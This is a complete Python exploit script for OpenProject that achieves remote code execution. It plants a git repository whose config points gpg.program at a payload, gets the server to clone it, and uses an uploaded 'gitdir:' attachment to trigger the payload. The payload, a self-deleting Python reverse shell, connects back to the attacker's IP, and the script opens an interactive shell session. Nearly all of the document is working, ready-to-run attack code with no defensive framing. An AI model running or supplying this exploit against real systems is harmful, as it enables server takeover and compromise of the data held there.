#!/usr/bin/env python3
import argparse, http.server, os, re, secrets, select, shutil, socket, subprocess, sys, tempfile, termios, threading, tty
import requests, urllib3
urllib3.disable_warnings()


def git(*args, stdin=None):
    return subprocess.run(["git", *args], input=stdin, capture_output=True, check=True).stdout


def build_repo(payload_path, payload):
    git("init", "-q", "--bare", "evil")
    tree = git("--git-dir", "evil", "hash-object", "-w", "-t", "tree", os.devnull).strip()
    commit = git("--git-dir", "evil", "commit-tree", "-m", "x", tree).strip()
    sig = b"\ngpgsig -----BEGIN PGP SIGNATURE-----\n \n AAAA\n -----END PGP SIGNATURE-----\n\n"
    body = git("--git-dir", "evil", "cat-file", "commit", commit).replace(b"\n\n", sig, 1)
    signed = git("--git-dir", "evil", "hash-object", "-w", "-t", "commit", "--stdin", stdin=body).strip()
    git("--git-dir", "evil", "branch", "-f", "master", signed.decode())
    with open("evil/config", "a") as f:
        f.write(f"[log]\n\tshowSignature = true\n[gpg]\n\tprogram = {payload_path}\n")

    os.mkdir("work")
    shutil.move("evil", "work/evil")
    with open("work/payload.sh", "w") as f:
        f.write(payload)
    os.chmod("work/payload.sh", 0o755)
    git("-C", "work", "-c", "init.defaultBranch=master", "init", "-q")
    git("-C", "work", "add", "-A")
    git("-C", "work", "-c", "user.name=x", "-c", "user.email=x@x", "-c", "commit.gpgsign=false",
        "commit", "--allow-empty-message", "-qm", "")
    git("clone", "-q", "--bare", "work", "x.git")
    git("-C", "x.git", "update-server-info")


def serve(ip, port):
    httpd = http.server.HTTPServer((ip, port), http.server.SimpleHTTPRequestHandler)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()


class OpenProject:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.s = requests.Session()
        self.s.verify = False
        self.s.headers["Sec-Fetch-Site"] = "same-origin"

    def get(self, path):
        return self.s.get(self.base + path)

    def post(self, path, **kwargs):
        return self.s.post(self.base + path, **kwargs)

    def token(self, path, action):
        html = self.get(path).text
        start = html.index(f'action="{action}"')
        return re.search(r'name="authenticity_token" value="([^"]+)"', html[start:start + 6000]).group(1)

    def login(self, user, password):
        token = self.token("/login", "/login")
        self.post("/login", data={"authenticity_token": token, "username": user, "password": password})

    def add_project(self, ident, repo_url):
        self.post("/api/v3/projects", json={"name": ident, "identifier": ident})
        modules = f"/projects/{ident}/settings/modules"
        self.post(modules, data=[
            ("authenticity_token", self.token(modules, modules)),
            ("_method", "patch"),
            ("project[enabled_module_names][]", "work_package_tracking"),
            ("project[enabled_module_names][]", "repository")])
        self.post(f"/projects/{ident}/repository", data={
            "authenticity_token": self.token(f"/projects/{ident}/settings/repository", f"/projects/{ident}/repository"),
            "scm_vendor": "git", "scm_type": "local", "repository[url]": repo_url})

    def upload_gitfile(self, target):
        resp = self.post("/api/v3/attachments", data={"metadata": '{"fileName":"gitfile.txt"}'},
                         files={"file": ("gitfile.txt", f"gitdir: {target}\n", "text/plain")})
        return resp.json()["id"]


def reverse_shell(ip, port, trigger):
    listener = socket.socket()
    listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    listener.bind((ip, port))
    listener.listen(1)
    print(f"[*] waiting for shell on {ip}:{port} ...")
    threading.Thread(target=trigger, daemon=True).start()

    conn, addr = listener.accept()
    print(f"[+] shell from {addr[0]}")
    raw = termios.tcgetattr(sys.stdin) if sys.stdin.isatty() else None
    if raw:
        tty.setraw(sys.stdin)
    try:
        while True:
            readable, _, _ = select.select([sys.stdin, conn], [], [])
            if sys.stdin in readable:
                conn.send(os.read(sys.stdin.fileno(), 1024))
            if conn in readable:
                data = conn.recv(4096)
                if not data:
                    break
                os.write(sys.stdout.fileno(), data)
    finally:
        if raw:
            termios.tcsetattr(sys.stdin, termios.TCSADRAIN, raw)


def parse_args():
    p = argparse.ArgumentParser()
    p.add_argument("-b", "--url", required=True)
    p.add_argument("-u", "--user", required=True)
    p.add_argument("-p", "--password", required=True)
    p.add_argument("-a", "--attacker-ip", required=True)
    p.add_argument("-w", "--http-port", type=int, default=18000)
    p.add_argument("-r", "--rev-port", type=int, default=1337)
    p.add_argument("-s", "--src", default="rce-src")
    p.add_argument("-d", "--dst", default="rce-dst")
    p.add_argument("--checkout-root", default="/app/repositories")
    p.add_argument("--attach-root", default="/var/openproject/assets/files/attachment/file")
    return p.parse_args()


def main():
    o = parse_args()
    suffix = secrets.token_hex(3)
    o.src, o.dst = f"{o.src}-{suffix}", f"{o.dst}-{suffix}"
    payload = ("#!/bin/sh\nrm -- \"$0\"\npython3 -c 'import socket,os,pty;s=socket.socket();"
               f's.connect(("{o.attacker_ip}",{o.rev_port}));'
               "[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn(\"/bin/sh\")' &\nexit 1\n")

    workdir = tempfile.mkdtemp(prefix="op-rce-")
    os.chdir(workdir)
    build_repo(f"{o.checkout_root}/{o.src}/payload.sh", payload)
    serve(o.attacker_ip, o.http_port)
    print(f"[*] serving attacker repo on {o.attacker_ip}:{o.http_port}")

    op = OpenProject(o.url)
    op.login(o.user, o.password)
    print(f"[+] logged in as {o.user}")

    op.add_project(o.src, f"http://{o.attacker_ip}:{o.http_port}/x.git")
    op.get(f"/projects/{o.src}/repository")
    print(f"[+] cloned attacker repo into {o.checkout_root}/{o.src}/")

    aid = op.upload_gitfile(f"{o.checkout_root}/{o.src}/evil")
    op.add_project(o.dst, f"{o.attach_root}/{aid}/gitfile.txt")
    print(f"[+] attachment {aid} registered as local repo of {o.dst}")

    reverse_shell(o.attacker_ip, o.rev_port, lambda: op.get(f"/projects/{o.dst}/repository"))


if __name__ == "__main__":
    main()
